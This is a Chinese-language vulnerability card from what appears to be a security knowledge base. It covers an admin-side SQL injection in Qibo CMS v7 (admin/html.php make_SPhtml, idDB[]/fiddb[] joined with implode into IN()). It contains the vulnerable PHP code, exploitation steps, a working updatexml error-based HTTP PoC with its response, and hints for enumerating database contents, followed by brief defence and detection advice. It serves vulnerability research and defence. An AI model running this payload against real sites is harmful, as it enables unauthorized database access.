---
id: web-generic-sqli-qibo-cms-admin-html-sphtml-iddb-implode-in-updatexml
title: 齐博CMS v7 后台 SQL 注入：admin/html.php make_SPhtml 的 idDB[]/fiddb[] 经 implode 直拼 IN() 条件，updatexml 报错回显
type: scenario
domain: web
path: web/generic/sqli
technique: qibo-cms-admin-html-sphtml-iddb-implode-in-injection
tags:
- php
- cms
- qibo
- sql-injection
- error-based
- updatexml
- implode
- admin
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1366
  verified_at: '2026-12-18T16:06:36+08:00'
  notes: '已对照原文全文与 11 张图片核对：admin/html.php make_SPhtml 分支（图 07 第 277 行 elseif($action=="make_SPhtml"&&$Apower[makehtml_make])）、fiddb/idDB 经 implode 拼 fid IN / id IN 与 SELECT id,fid FROM {$pre}special WHERE $SQL LIMIT 3000 源码与原文一致；idDB=1 非数组时页面报 id IN () LIMIT 3000 1064（图 08）、空格被吃成 id IN (1) LIMIT 3000（图 09）、改用 + 与 %23 后 updatexml 回显 XPATH syntax error: ''~root@localhost~'' 1105（图 10/11）均与卡片一致。无来源 URL/作者/比赛名，domain=web 与 path=web/generic/sqli 首段一致，无 affected_versions 声明。dedup 复核：与 TinyShop/YXcms 后台 implode 注入及其它 CMS 后台报错注入卡仅 related，非同链。未执行 PoC。'
url: /docs/web/generic/sqli/web-generic-sqli-qibo-cms-admin-html-sphtml-iddb-implode-in-updatexml/
draft: false
kb_aliases:
- 齐博CMS 后台注入
- make_SPhtml 注入
- idDB[] 注入
- fiddb 注入
- implode IN 注入
- qibo html.php SQL 注入
---

## 一句话结论

齐博CMS v7 后台 `admin/html.php` 的 `action=make_SPhtml` 分支把 GET 数组 `idDB[]`（或 `fiddb[]`）`implode(",", ...)` 后直接拼成 `id IN ($string)` / `fid IN ($stringFID)`，再拼进 `$db->query("SELECT id,fid FROM {$pre}special WHERE $SQL LIMIT 3000")`；管理员在 `idDB[]` 元素里写 `1)+and+(updatexml(1,concat(0x7e,(select+user()),0x7e),1))%23` 即可闭合 `IN(` 的括号做报错注入，回显 `XPATH syntax error: '~root@localhost~'`。

## 原理

- **入口**：后台 `admin/index.php?lfj=html&action=make_SPhtml`（`lfj` 为功能文件名；`action=make_SPhtml` 命中 `admin/html.php` 的 `elseif($action=="make_SPhtml"&&$Apower[makehtml_make])`，需要后台登录与 `makehtml_make` 权限）。
- **注入点**（`admin/html.php` 第 296 行附近）：

  ```php
  if($fiddb){
      $stringFID=implode(",",$fiddb);
      $SQL=" fid IN ($stringFID) ";
  }elseif($idDB){
      $string=implode(",",$idDB);
      $SQL=" id IN ($string) ";
  }
  $str="<?php\r\n\$weburl='$WEBURL&step=end';\r\n";
  $query = $db->query("SELECT id,fid FROM {$pre}special WHERE $SQL LIMIT 3000");
  ```

  `$idDB`、`$fiddb` 都是 GET 传入的数组参数：PHP 把 `idDB[]=...` 解析成数组，`implode(",", $idDB)` 后原样拼进 `IN (...)`，中间没有任何过滤或转义。
- **需要数组**：直接 `idDB=1` 会把 `implode` 作用在字符串上，拼接出 `id IN ()`（空）并报 1064 语法错（`near ') LIMIT 3000'`），所以要用 `idDB[]=1...` 让参数成为数组。
- **URL 编码细节**：payload 里的空格要写成 `+`、`#` 要编码为 `%23`；否则浏览器/服务器会把 `)` 后面的内容“吃掉”（原文 Burp 对比：未编码时 SQL 变成 `id IN (1) LIMIT 3000`，注入不生效）。
- **报错回显**：最终 SQL 形如 `SELECT id,fid FROM qb_special WHERE id IN (1) and (updatexml(1,concat(0x7e,(select user()),0x7e),1))# LIMIT 3000`，MySQL 的 updatexml 报 `XPATH syntax error: '~root@localhost~'`（1105）。
- 为什么成立：`IN()` 的括号被 `idDB[]` 元素里的 `)` 闭合，后接 `and (...)` 任意条件；`#` 注释掉尾部 `LIMIT 3000`。同文件 `fiddb[]` 走 `fid IN (...)` 分支同样可注入。

## 触发条件

- 齐博CMS v7 后台已登录且拥有 `makehtml_make` 权限（专题页生成静态功能）。
- `admin/index.php?lfj=html&action=make_SPhtml` 可达，`idDB[]`/`fiddb[]` 参数可控。
- MySQL 数据库开启报错回显（updatexml 报错可用于回显）。

## 利用步骤

1. 访问 `admin/index.php?lfj=html&action=make_SPhtml&idDB=1` 确认命中该分支：页面报 `SELECT id,fid FROM qb_special WHERE id IN () LIMIT 3000` 语法错误。
2. 改用数组参数并闭合括号（空格用 `+`，`#` 用 `%23`）：
   `idDB[]=1)+and+(updatexml(1,concat(0x7e,(select+user()),0x7e),1))%23`
3. 页面 `数据库连接出错:...XPATH syntax error: '~root@localhost~'` 即注入成功并回显 `user()`。
4. 替换 updatexml 里的子查询读库名/表名/字段（如 `database()`、`group_concat(table_name) from information_schema.tables where table_schema=database()`）；或换 `fiddb[]` 走 `fid IN (...)` 分支。

## PoC

```http
GET /7bocms/admin/index.php?lfj=html&action=make_SPhtml&idDB[]=1)+and+(updatexml(1,concat(0x7e,(select+user()),0x7e),1))%23 HTTP/1.1
Host: 127.0.0.1:12345
Cookie: <admin session>
```

```text
# 响应：
数据库连接出错:SELECT id,fid FROM qb_special WHERE id IN (1) and (updatexml(1,concat(0x7e,(select user()),0x7e),1))# LIMIT 3000
XPATH syntax error: '~root@localhost~'
```

## 变体与关联

- 变体：同分支 `fiddb[]` 数组 → `fid IN ($stringFID)` 同样可注入。
- 关联：同类的「后台数组参数 implode 后直拼 IN()」注入：[[web-generic-sqli-tinyshop-admin-goods-set-online-id-where-in-time-blind]]、[[web-generic-sqli-yxcms-fragment-delid-in-string-where-dnslog]]。
- 同 CMS 其它卡：[[web-php-rce-qibo-cms-variable-overwrite-eval-db-webshell]]、[[web-php-deserialization-qibo-cms-image-headers-phar-avatar-thinkphp50-webshell]]。
- 边界：需后台权限与 `makehtml_make` 权限；`updatexml` 报错被关（display_errors）时可改时间/布尔盲注；idDB 不是数组时 implode 报错。

## 检测与防御

- 校验 `idDB`/`fiddb` 每个元素为整数：`array_map('intval', ...)` 或逐个校验 `is_numeric` 后再拼；更好用参数绑定/prepare。
- 关闭外网的 SQL 报错展示；后台权限最小化。
- 检测：后台 `lfj=html` 请求的 `idDB[]`/`fiddb[]` 含 `)`、`and`、`updatexml`、`select` 等关键字；异常错误页面/回显。
